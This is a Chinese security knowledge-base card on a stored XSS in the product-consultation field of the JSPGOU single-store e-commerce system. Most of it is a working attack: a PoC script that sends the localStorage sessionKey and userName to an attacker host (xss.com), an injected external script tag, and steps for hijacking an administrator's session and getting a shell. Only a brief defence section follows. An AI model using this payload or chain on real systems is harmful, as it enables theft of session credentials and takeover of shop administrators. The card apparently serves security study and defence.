---
id: web-generic-xss-jspgou-product-consultation-stored-localstorage-sessionkey-theft
title: JSPGOU 单店版前台「商品咨询」存储型 XSS：payload 读 localStorage 的 sessionKey 外带——该系统 Cookie 形同虚设，sessionKey 才是会话凭据
type: scenario
domain: web
path: web/generic/xss
technique: stored-xss-localstorage-sessionkey-theft
tags:
- xss
- stored-xss
- jspgou
- localstorage
- sessionkey
- session-hijacking
- data-exfiltration
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T11:09:27+08:00'
  notes: 已对照原文全文与 7 张截图核对：商品详情页 127.0.0.1:8081/sanxing/57.htm 的商品咨询『咨询内容』注入 <script src=.../myjs/sessionKey.js></script>、jsExp 用 new Image 外带 document.location.href + localStorage userName 与 sessionKey（payload 与原文一致）、Cookie 形同虚设以 sessionKey 为凭据、admin 会话 permission 为 *、原文总结（后台过滤但前台执行；修复建议真正校验 Cookie/不过度依赖 sessionKey）均一致；原文未给受影响版本区间（『理论通杀所有版本』为笼统表述），affected_versions 保持省略；CVE 无；domain=web 与 path 首段一致；无比赛名/题目名/靶场名/来源 URL/文章 ID；未在本机复现。
url: /docs/web/generic/xss/web-generic-xss-jspgou-product-consultation-stored-localstorage-sessionkey-theft/
draft: false
kb_aliases:
- JSPGOU 存储型 XSS
- 商品咨询 XSS
- localStorage sessionKey 窃取
- XSS 打 sessionKey
- sessionKey 外带
- 前台存储型 XSS 打管理员
---

## 一句话结论

JSPGOU 单店版 v6.0 前台商品详情页的「商品咨询」提问内容可提交 `<script>` 等任意 HTML 并存储、在咨询列表原样展示，形成可同时打用户与管理员的存储型 XSS；该系统的 Cookie 是摆设——真正用于鉴权的是登录后存在 localStorage 的 sessionKey，因此 payload 不必取 cookie，只需读 `localStorage.getItem("userName")` 与 `localStorage.getItem("sessionKey")` 外带，拿到管理员的 sessionKey 即可接管其会话（配合登录响应替换，见关联卡）。

## 原理

- **入口：商品详情页「商品咨询」**。在商品页的咨询输入框（「提问」）提交内容后会被存储并展示在商品咨询列表（不转义输出）。提交 `<script src="http://attacker/myjs/sessionKey.js"></script>`，等管理员/其他用户浏览该商品页时脚本即执行。
- **凭据在 localStorage，不在 cookie**：该系统的登录态并不靠 Cookie 校验——Cookie 在鉴权中形同虚设，`sessionKey` 在整个运行过程中起决定作用：登录后服务端下发 sessionKey，前端存入 localStorage，后续每个 API 请求都带上 sessionKey（及 sign）鉴权。所以打 XSS 连 `document.cookie` 都不用取，只取 sessionKey 即可。
- **payload**：用 `new Image()` 把当前 URL、`localStorage.getItem("userName")`、`localStorage.getItem("sessionKey")` 拼到 `http://<xss 平台>/?keepsession=1&location=…&User=…&sessionKey=…` 外带（详见 PoC）。
- **为什么能打到管理员**：管理员日常也会访问前台商品页；即便后端的渲染会过滤掉这些代码，前台页面本身仍会执行该脚本。无论 admin 先登前台还是先登后台，都会在本机生成并保存 sessionKey，只要访问到被注入的页面就中招。
- **命中之后**：用偷到的 sessionKey 接管管理员会话——用 Burp 的响应体匹配替换把登录失败响应换成带该 sessionKey 的 success JSON，任意账号密码登录即成为管理员（见关联卡），随后进后台资源管理上传 Getshell。

## 触发条件

- 目标为 JSPGOU 单店版（前台商品咨询等用户可控内容未做 HTML 转义、存储后回显）。
- 系统把会话凭据 sessionKey 存在 localStorage 而非 httpOnly cookie、服务端按 sessionKey 鉴权（该 CMS 的机制）。
- 受害者（含管理员）浏览器访问到被注入的页面。
- 攻击者具备外带接收端（XSS 平台或自建）。

## 利用步骤

1. 打开任意商品详情页 → 商品咨询 → 提问，在内容里提交外部脚本引用：`<script src="http://<attacker>/myjs/sessionKey.js"></script>`（或直接内联 jsExp）。
2. 等待用户/管理员访问该商品页；页面加载后执行 jsExp：读取 localStorage 的 userName 与 sessionKey，以图片请求外带到 `http://xss.com/XSS/?keepsession=1&location=...&User=...&sessionKey=...`。
3. 从外带日志中取 sessionKey（管理员会话带 `permission:"*"`）。
4. 用该 sessionKey 接管会话（走关联卡：Burp Match and Replace 替换登录响应体）。

## PoC

```js
var website = "http://xss.com/XSS/";
(function() {
    (new Image()).src = website + '/?keepsession=1&location=' + escape((function() {
        try { return document.location.href } catch (e) { return '' }
    })()) + '&User=' + escape((function() {
        try { return localStorage.getItem("userName") } catch (e) { return '' }
    })()) + '&sessionKey=' + escape((function() {
        try { return localStorage.getItem("sessionKey") } catch (e) { return '' }
    })());
})();
```

```html
<script src="http://attacker/myjs/sessionKey.js"></script>
```

（原文截图：商品详情页 `商品咨询` 的「咨询内容」输入框中填入的即为上述外部脚本引用。）

## 变体与关联

- 后续接管：[[web-generic-auth-login-response-replace-stolen-sessionkey-admin]]
- 同类「XSS 偷 localStorage 令牌而非 cookie」：[[web-generic-xss-img-attr-injection-localstorage-token-exfil]]
- 相关：[[web-generic-auth-frontend-aes-key-iv-sessionstorage-localstorage-ua-stability]]（localStorage 存前端加密相关状态）
- 变体：其它用户可控输出点（咨询、评价、留言等）；若 sessionKey 改存 httpOnly cookie 则该链失效。

## 检测与防御

- 对用户可控内容（商品咨询等）输出做 HTML 转义；富文本用白名单过滤。
- 会话凭据改用 httpOnly + Secure + SameSite cookie，并在服务端真正校验 Cookie（原文总结：把 Cookie 真正校验起来，不要过度依赖 sessionKey）。
- 检测：咨询内容出现 `<script>` 或外链脚本；同一 sessionKey 在异常 IP/UA 上被使用。
